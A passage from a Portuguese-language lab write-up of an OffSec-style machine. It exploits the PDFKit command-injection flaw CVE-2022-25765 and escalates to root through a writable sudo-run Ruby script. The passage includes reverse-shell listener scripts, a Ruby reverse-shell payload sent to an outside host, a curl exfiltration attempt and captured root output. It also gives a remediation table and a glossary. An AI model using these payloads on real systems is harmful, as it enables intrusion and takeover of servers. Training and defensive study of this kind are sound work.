```python
import socket
import time

HOST = '0.0.0.0'
PORT = 4459

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind((HOST, PORT))
s.listen(1)
s.settimeout(20)

print(f"[*] Listening on {PORT} for ROOT shell...")
try:
    conn, addr = s.accept()
    print(f"[+] Connected from {addr}")
    conn.settimeout(5)

    commands = [
        'id\n',
        'whoami\n',
        'find /root -name "*.txt" 2>/dev/null | xargs cat 2>/dev/null\n',
        'hostname\n',
    ]

    output = ''
    for cmd in commands:
        print(f"[>] {cmd.strip()}")
        conn.send(cmd.encode())
        time.sleep(3)
        try:
            data = b''
            while True:
                chunk = conn.recv(4096)
                if not chunk:
                    break
                data += chunk
        except socket.timeout:
            pass
        output += data.decode(errors='replace')

    print('[ROOT OUTPUT]')
    print(output)
    conn.close()
except Exception as e:
    print(f'Error: {e}')
s.close()
```

**Handler Python para disparar o sudo (no shell de andrew) — `/tmp/interact_sudo.py`:**

```python
import socket
import time

HOST = '0.0.0.0'
PORT = 4460

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind((HOST, PORT))
s.listen(1)
s.settimeout(20)

print(f"[*] Listening on {PORT} for andrew shell to run sudo...")
try:
    conn, addr = s.accept()
    print(f"[+] Andrew shell connected from {addr}")
    conn.settimeout(8)

    cmd = 'sudo /usr/bin/ruby /home/andrew/app/app.rb &\n'
    print(f"[>] Sending: {cmd.strip()}")
    conn.send(cmd.encode())
    time.sleep(10)

    try:
        data = b''
        while True:
            chunk = conn.recv(4096)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    print(f"[<] Response: {data.decode(errors='replace')}")
    conn.close()
except Exception as e:
    print(f'Error: {e}')
s.close()
```

**Sequência de execução:**

```bash
# Terminal 1: handler para o shell root
python3 /tmp/interact_root.py &

# Terminal 2: handler para andrew rodar sudo
python3 /tmp/interact_sudo.py &

# Disparar exploit para obter shell de andrew e rodar sudo
python3 -c "
import requests
from urllib.parse import quote
payload = 'http://%20\`ruby -rsocket -e\'spawn(\"sh\",[:in,:out,:err]=>TCPSocket.new(\"192.168.45.205\",\"4460\"))\'\`'
data = 'url=' + quote(payload, safe='')
r = requests.post('http://192.168.134.22:3000/pdf', data=data, headers={'Content-Type':'application/x-www-form-urlencoded'})
print('exploit sent, status:', r.status_code)
"
```

**Saída do handler de root:**

```
[*] Listening on 4459 for ROOT shell...
[+] Connected from ('192.168.134.22', 57486)
[>] id
[>] whoami
[>] find /root -name "*.txt" 2>/dev/null | xargs cat 2>/dev/null
[>] hostname
[ROOT OUTPUT]
bash: cannot set terminal process group (965): Inappropriate ioctl for device
bash: no job control in this shell
root@rubydome:/home/andrew/app# id
uid=0(root) gid=0(root) groups=0(root)
root@rubydome:/home/andrew/app# whoami
root
root@rubydome:/home/andrew/app# find /root -name "*.txt" 2>/dev/null | xargs cat 2>/dev/null
b3ce7454bd80ab8f1a54c51273c150d4
root@rubydome:/home/andrew/app# hostname
rubydome
```

**Nota sobre o aviso `bash: cannot set terminal process group`:** este aviso é cosmético — aparece porque o bash foi iniciado sem um terminal de controle (PTY). O shell funciona normalmente para execução de comandos. Para estabilizar em PTY completo, ver seção de Glossário (PTY).

**Flag de root:** `b3ce7454bd80ab8f1a54c51273c150d4`

---

## 9. Troubleshooting — O que não funcionou de primeira

### Tentativa 1 — `nc` em background com redirecionamento para arquivo

```bash
nc -lnvp 4455 &>/tmp/nc_shell.txt &
```

**O que aconteceu:** a conexão foi recebida (confirmado pelo log `connect to [192.168.45.205] from...`), mas era impossível enviar comandos interativamente. Em ambientes não-interativos, o stdin do processo em background não está conectado ao terminal — qualquer `echo "cmd" | nc` ou escrita via `/proc/PID/fd/0` seria necessária, mas frágil.

**Decisão:** substituir `nc` por handler Python que controla envio e recepção programaticamente via socket.

### Tentativa 2 — Exfiltração via HTTP server + curl no alvo

```bash
# No atacante:
python3 -m http.server 8888 &
# No exploit: curl -s "http://192.168.45.205:8888/$(id)"
```

**O que aconteceu:** nenhuma requisição chegou ao servidor HTTP. Hipótese: a complexidade do payload com `$()` e URL encoding aninhado não foi interpretada corretamente pelo shell não-interativo do subcomando PDFKit.

**Decisão:** usar o handler Python com socket direto — mais simples e sem dependência de URL encoding adicional.

---

## 10. Cadeia de Exploração Resumida

```
nmap -p- (etapa 1) → portas 22, 3000
    ↓
nmap -p22,3000 -sC -sV (etapa 2) → WEBrick/1.7.0 Ruby/3.0.2, RubyDome HTML to PDF
    ↓
curl -sI + whatweb → sem vhost, sem redirect
    ↓
curl HTML → formulário POST /pdf, campo name="url"
    ↓
searchsploit pdfkit → CVE-2022-25765, ruby/local/51293.py
    ↓
python3 51293.py -s 192.168.45.205 4457 -w http://192.168.134.22:3000/pdf -p url
    ↓
shell como andrew (uid=1001)
    ↓
sudo -l → (ALL) NOPASSWD: /usr/bin/ruby /home/andrew/app/app.rb
    ↓
find / -name "app.rb" → /home/andrew/app/app.rb (andrew tem escrita)
    ↓
echo 'system("bash reverse shell")' | cat - app.rb > tmp && mv tmp app.rb
    ↓
sudo /usr/bin/ruby /home/andrew/app/app.rb
    ↓
root shell (uid=0) → proof.txt: b3ce7454bd80ab8f1a54c51273c150d4
```

---

## 11. Tabela Causa-Raiz e Correção

| Vulnerabilidade | Causa raiz | Correção |
|---|---|---|
| CVE-2022-25765 (PDFKit RCE) | `PDFKit.new(url)` passa a URL diretamente ao `wkhtmltopdf` sem sanitizar metacaracteres de shell (backtick, `$()`, `|`, `;`) | Atualizar para `pdfkit >= 0.8.7.3` (patch do vendor). Alternativa: validar que a URL contém apenas caracteres permitidos antes de passá-la ao PDFKit (`URI.parse + allowlist de scheme`) |
| Sudo NOPASSWD sobre arquivo modificável | A regra `sudo /usr/bin/ruby /home/andrew/app.rb` permite que o owner do arquivo injete código arbitrário que será executado como root | Nunca conceder sudo sobre um arquivo que o próprio usuário pode escrever. Se a execução como root for necessária, usar um wrapper em `/usr/local/bin/` de propriedade de root com permissões `755` |
| Usuário de aplicação no grupo `sudo` | `andrew` foi adicionado ao grupo `sudo`, desnecessário para uma aplicação web | Remover do grupo `sudo`. Aplicações web devem rodar com usuário de serviço sem privilégios de sudo |

---

## 12. Checklist Final — O Que Sempre Observar

- [ ] **Nmap — etapa 1 primeiro, sempre.** Serviços em portas não-padrão (como 3000) só aparecem com `-p-`.
- [ ] **Inspecionar o HTML do formulário antes de rodar o exploit.** O nome do campo (`name="url"`) pode diferir do que o exploit assume como padrão. Ver [Fase 2](#4-fase-2--enumeração-web).
- [ ] **HTTP 500 ≠ exploit falhou.** Em PDFKit RCE, o servidor sempre retorna 500 porque a URL é inválida. O comando já foi executado.
- [ ] **`sudo -l` é o primeiro check pós-shell, sempre.** Mais rápido que LinPEAS e funcionou aqui.
- [ ] **Sudo sobre arquivo modificável pelo owner é privesc trivial.** Verificar permissões com `ls -la` no arquivo referenciado.
- [ ] **Flags OffSec são `local.txt` e `proof.txt`, não `user.txt`/`root.txt`.** Usar `find /home -name "*.txt"` e `find /root -name "*.txt"`.
- [ ] **nc em background sem PTY não é interativo.** Usar handler Python, socat, ou rlwrap para sessões que precisam de envio de comandos.

---

## 13. Glossário

| Termo | Definição |
|---|---|
| **CVE** | Common Vulnerabilities and Exposures — sistema de identificação de vulnerabilidades públicas. CVE-2022-25765 = vulnerabilidade número 25765 de 2022. |
| **RCE** | Remote Code Execution — execução de código arbitrário no servidor remoto sem acesso físico ou credencial prévia. |
| **PDFKit** | Gem (biblioteca) Ruby que converte HTML para PDF usando `wkhtmltopdf` como processo filho. Versões `<= 0.8.7.2` são vulneráveis ao CVE-2022-25765. |
| **wkhtmltopdf** | Programa de linha de comando que renderiza HTML usando o engine WebKit e exporta como PDF. É chamado pelo PDFKit via `system()`. |
| **WEBrick** | Servidor HTTP embutido do Ruby. Alternativa simples ao Puma/Unicorn; comum em desenvolvimento e em apps Sinatra leves. |
| **Sinatra** | Framework Ruby minimalista para apps web. Define rotas com `get '/' do ... end` e `post '/pdf' do ... end`. |
| **Gem** | Pacote (biblioteca ou app) para a linguagem Ruby, instalado via `gem install` ou gerenciado pelo Bundler. |
| **Subcomando (backtick)** | Em shells Unix, texto entre backticks (`` `cmd` ``) ou `$(cmd)` é executado como subcomando e o resultado é substituído na linha original. É o mecanismo explorado neste CVE. |
| **Reverse shell** | Shell em que a máquina alvo *inicia* a conexão TCP em direção ao atacante. Útil quando firewalls bloqueiam conexões de entrada ao alvo. |
| **PTY** | Pseudo-Terminal — emulação de terminal que permite job control, readline, etc. Shells reversos sem PTY funcionam para execução de comandos, mas não para programas interativos (vi, top, su). |
| **Sudo** | Utilitário Unix que permite a um usuário executar comandos com privilégios de outro usuário (normalmente root), conforme regras em `/etc/sudoers`. |
| **NOPASSWD** | Diretiva do sudoers que permite rodar o comando sudo sem solicitar senha. Aumenta risco de abuso se o usuário for comprometido. |
| **NSE** | Nmap Scripting Engine — sistema de scripts Lua integrado ao nmap. `-sC` roda os scripts da categoria `default`. |
| **CMS** | Content Management System — sistema de gerenciamento de conteúdo web (WordPress, Joomla, Drupal, etc.). Não aplicável aqui, mas mencionado no fluxo de decisão de enumeração. |
| **GTFOBins** | Banco de dados de técnicas de escalação de privilégios usando binários Unix comuns via sudo, SUID, capabilities, etc. URL: https://gtfobins.github.io |
| **NVD** | National Vulnerability Database — base oficial do NIST com detalhes de CVEs, CVSS scores e mitigações. URL: https://nvd.nist.gov |
| **Exploit-DB** | Banco de dados público de exploits. Ferramenta `searchsploit` consulta a cópia local offline. URL: https://www.exploit-db.com |
